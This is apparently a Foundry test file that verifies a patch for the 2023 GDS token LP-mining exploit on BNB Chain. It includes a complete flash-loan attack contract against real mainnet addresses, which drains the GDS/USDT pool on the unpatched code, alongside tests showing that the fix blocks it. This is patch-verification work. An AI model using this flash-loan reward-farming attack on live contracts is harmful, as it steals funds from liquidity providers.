// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the GDS (Jan 2023) LP-mining exploit.
//
// The fix (patch/fix.diff): GDSToken._settlementLpMining() pays LP mining on the LP an
// account has staked in GDS (new stakeLp/unstakeLp, new `stakedLp` mapping appended after
// the last state variable) instead of on IERC20(gdsUsdtPair).balanceOf(account) read at
// settlement time. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/GDS.sol) compiled with the on-chain contract's exact compiler
// settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-01-GDS_exp --match-path test/GDS_patch.sol -vv

interface IGDSPatched is IERC20 {
    function pureUsdtToToken(uint256 _uAmount) external view returns (uint256);
    function stakeLp(uint256 _amount) external returns (bool);
    function unstakeLp(uint256 _amount) external returns (bool);
    function stakedLp(address) external view returns (uint256);
    function lastEpoch(address) external view returns (uint256);
    function currentEpoch() external view returns (uint256);
    function everyEpochLpReward(uint256) external view returns (uint256);
    function everyDayLpMiningAmount() external view returns (uint256);
    function lpPoolContract() external view returns (address);
    function isActivated(address) external view returns (bool);
}

interface ISwapFlashLoanP {
    function flashLoan(address receiver, address token, uint256 amount, bytes memory params) external;
}

IGDSPatched constant GDS = IGDSPatched(0xC1Bb12560468fb255A8e8431BDF883CC4cB3d278);
IERC20 constant USDT_ = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant WBNB_ = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0x4526C263571eb57110D161b41df8FD073Df3C44A);
ISwapFlashLoanP constant SWAP_FLASH_LOAN = ISwapFlashLoanP(0x28ec0B36F0819ecB5005cAB836F4ED5a2eCa4D13);
address constant DODO = 0x26d0c625e5F5D6de034495fbDe1F6e9377185618;
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The ClaimReward helper from test/GDS_exp.sol, unchanged.
contract PatchClaimReward {
    address Owner;

    constructor() {
        Owner = msg.sender;
    }

    function transferToken() external {
        GDS.transfer(DEAD, GDS.pureUsdtToToken(100 * 1e18));
        PAIR.transfer(Owner, PAIR.balanceOf(address(this)));
    }

    function withdraw() external {
        GDS.transfer(DEAD, 10_000);
        PAIR.transfer(Owner, PAIR.balanceOf(address(this)));
        GDS.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(GDS);
        path[1] = address(USDT_);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            GDS.balanceOf(address(this)), 0, path, Owner, block.timestamp
        );
    }
}

/// The DeFiHackLabs attack from test/GDS_exp.sol, moved into its own contract so it can
/// run against both versions. farm() is everything before the PoC's
/// `cheats.roll(block.number + 1100)`, drain() everything after it.
contract GDSAttacker {
    address[] contractList;
    uint256 PerContractGDSAmount;
    uint256 SwapFlashLoanAmount;
    uint256 dodoFlashLoanAmount;

    function farm() external payable {
        address(WBNB_).call{value: 50 ether}("");
        WBNBToUSDT();
        USDTToGDS(10 * 1e18);
        GDSUSDTAddLiquidity(10 * 1e18, GDS.balanceOf(address(this)));
        USDTToGDS(USDT_.balanceOf(address(this)));
        PerContractGDSAmount = GDS.balanceOf(address(this)) / 100;
        ClaimRewardFactory();
    }

    function drain() external {
        SwapFlashLoanAmount = USDT_.balanceOf(address(SWAP_FLASH_LOAN));
        SWAP_FLASH_LOAN.flashLoan(address(this), address(USDT_), SwapFlashLoanAmount, new bytes(1));
    }

    function executeOperation(address, address, uint256, uint256, bytes calldata) external {
        dodoFlashLoanAmount = USDT_.balanceOf(DODO);
        DVM(DODO).flashLoan(0, dodoFlashLoanAmount, address(this), new bytes(1));
        USDT_.transfer(address(SWAP_FLASH_LOAN), SwapFlashLoanAmount * 10_000 / 9992 + 1000);
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        USDTToGDS(600_000 * 1e18);
        GDSUSDTAddLiquidity(USDT_.balanceOf(address(this)), GDS.balanceOf(address(this)));
        WithdrawRewardFactory();
        GDSUSDTRemovLiquidity();
        GDSToUSDT();
        USDT_.transfer(DODO, dodoFlashLoanAmount);
    }

    function ClaimRewardFactory() internal {
        for (uint256 i = 0; i < 100; i++) {
            PatchClaimReward claim = new PatchClaimReward();
            contractList.push(address(claim));
            PAIR.transfer(address(claim), PAIR.balanceOf(address(this)));
            GDS.transfer(address(claim), PerContractGDSAmount);
            claim.transferToken();
        }
    }

    function WithdrawRewardFactory() internal {
        for (uint256 i = 0; i < 100; i++) {
            PAIR.transfer(contractList[i], PAIR.balanceOf(address(this)));
            PatchClaimReward(contractList[i]).withdraw();
        }
    }

    function WBNBToUSDT() internal {
        WBNB_.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_);
        path[1] = address(USDT_);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB_.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    function USDTToGDS(uint256 USDTAmount) internal {
        USDT_.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT_);
        path[1] = address(GDS);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(USDTAmount, 0, path, address(this), block.timestamp);
    }

    function GDSUSDTAddLiquidity(uint256 USDTAmount, uint256 GDSAmount) internal {
        USDT_.approve(address(ROUTER), type(uint256).max);
        GDS.approve(address(ROUTER), type(uint256).max);
        ROUTER.addLiquidity(address(USDT_), address(GDS), USDTAmount, GDSAmount, 0, 0, address(this), block.timestamp);
    }

    function GDSUSDTRemovLiquidity() internal {
        PAIR.approve(address(ROUTER), type(uint256).max);
        ROUTER.removeLiquidity(address(USDT_), address(GDS), PAIR.balanceOf(address(this)), 0, 0, address(this), block.timestamp);
    }

    function GDSToUSDT() internal {
        GDS.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(GDS);
        path[1] = address(USDT_);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            GDS.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract GDSPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc1bb12560468fb255a8e8431bdf883cc4cb3d278.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 24_449_918);
        vm.label(address(GDS), "GDS");
        vm.label(address(USDT_), "USDT");
        vm.label(address(PAIR), "GDS/USDT Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(GDS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _farm() internal returns (GDSAttacker attacker) {
        attacker = new GDSAttacker{salt: keccak256("gds-patch")}();
        vm.deal(address(this), 50 ether);
        attacker.farm{value: 50 ether}();
        vm.roll(block.number + 1100); // as in the PoC
    }

    /// Control: on the original code the same attack drains the pool's USDT.
    function test_vulnerable_lpMiningDrainsUsdt() public {
        uint256 pairUsdtBefore = USDT_.balanceOf(address(PAIR));
        uint256 lpPoolBefore = GDS.balanceOf(GDS.lpPoolContract());
        GDSAttacker attacker = _farm();
        attacker.drain();
        uint256 profit = USDT_.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT (seed was 50 BNB)", profit, 18);
        emit log_named_decimal_uint("vulnerable: LP mining paid out (GDS)", lpPoolBefore - GDS.balanceOf(GDS.lpPoolContract()), 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT_.balanceOf(address(PAIR)), 18);
        assertGt(profit, 200_000 ether, "the original GDS pays the flash-loaned LP");
    }

    /// The patched contract: the same attack earns no LP mining, cannot repay the flash
    /// loans and reverts; the pool and the LP reward pool keep their funds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        GDSAttacker attacker = _farm();
        uint256 pairUsdtBefore = USDT_.balanceOf(address(PAIR));
        uint256 lpPoolBefore = GDS.balanceOf(GDS.lpPoolContract());
        uint256 attackerUsdtBefore = USDT_.balanceOf(address(attacker));

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.drain();

        emit log_named_decimal_uint("patched: attacker USDT", USDT_.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT", USDT_.balanceOf(address(PAIR)), 18);
        assertEq(USDT_.balanceOf(address(attacker)), attackerUsdtBefore, "attacker gains nothing");
        assertEq(USDT_.balanceOf(address(PAIR)), pairUsdtBefore, "pool USDT untouched");
        assertEq(GDS.balanceOf(GDS.lpPoolContract()), lpPoolBefore, "no LP mining paid");
    }

    /// The patch keeps LP mining working: LP staked across an epoch earns its pro-rata
    /// share, LP merely held in the wallet earns nothing, and unstaking returns the LP.
    function test_patched_stakedLpEarnsMining() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 aliceLp = _becomeLp(alice);
        uint256 bobLp = _becomeLp(bob);

        vm.startPrank(alice);
        PAIR.approve(address(GDS), aliceLp);
        GDS.stakeLp(aliceLp);
        vm.stopPrank();
        assertEq(GDS.stakedLp(alice), aliceLp, "LP staked");
        assertEq(PAIR.balanceOf(alice), 0, "LP held by GDS");
        uint256 startEpoch = GDS.lastEpoch(alice);
        assertGt(startEpoch, 0, "alice registered for LP mining");

        vm.roll(block.number + 28_800 * 2); // two GDS days

        // Settle both via a transfer to `dead` (as the PoC's helpers do).
        address lpPool = GDS.lpPoolContract();
        uint256 poolBefore = GDS.balanceOf(lpPool);
        vm.prank(alice);
        GDS.transfer(DEAD, 1e18);
        uint256 endEpoch = GDS.lastEpoch(alice);
        assertGt(endEpoch, startEpoch, "an epoch elapsed");
        uint256 expected;
        for (uint256 i = startEpoch; i < endEpoch; i++) {
            expected += GDS.everyEpochLpReward(i) + GDS.everyDayLpMiningAmount();
        }
        expected = expected * aliceLp / PAIR.totalSupply();
        uint256 paidToAlice = poolBefore - GDS.balanceOf(lpPool);
        emit log_named_decimal_uint("patched: alice staked LP", aliceLp, 18);
        emit log_named_decimal_uint("patched: alice LP mining reward (GDS)", paidToAlice, 18);
        assertGt(paidToAlice, 0, "staked LP earns mining");
        assertEq(paidToAlice, expected, "pro-rata share of the elapsed epochs");

        poolBefore = GDS.balanceOf(lpPool);
        vm.prank(bob);
        GDS.transfer(DEAD, 1e18);
        assertEq(GDS.balanceOf(lpPool), poolBefore, "unstaked LP in the wallet earns nothing");
        assertEq(PAIR.balanceOf(bob), bobLp);

        vm.prank(alice);
        GDS.unstakeLp(aliceLp);
        assertEq(PAIR.balanceOf(alice), aliceLp, "unstake returns the LP");
        assertEq(GDS.stakedLp(alice), 0);
        assertEq(GDS.lastEpoch(alice), 0);
    }

    /// An honest user buys GDS, activates (burns >= 100 USDT worth to `dead`) and adds liquidity.
    function _becomeLp(address user) internal returns (uint256 lp) {
        deal(address(USDT_), user, 20_000 ether);
        vm.startPrank(user);
        USDT_.approve(address(ROUTER), type(uint256).max);
        GDS.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT_);
        path[1] = address(GDS);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(10_000 ether, 0, path, user, block.timestamp);
        GDS.transfer(DEAD, GDS.pureUsdtToToken(100 ether) + 1);
        ROUTER.addLiquidity(address(USDT_), address(GDS), 9_000 ether, GDS.balanceOf(user), 0, 0, user, block.timestamp);
        vm.stopPrank();
        assertTrue(GDS.isActivated(user), "activated");
        lp = PAIR.balanceOf(user);
        assertGt(lp, 0);
    }
}
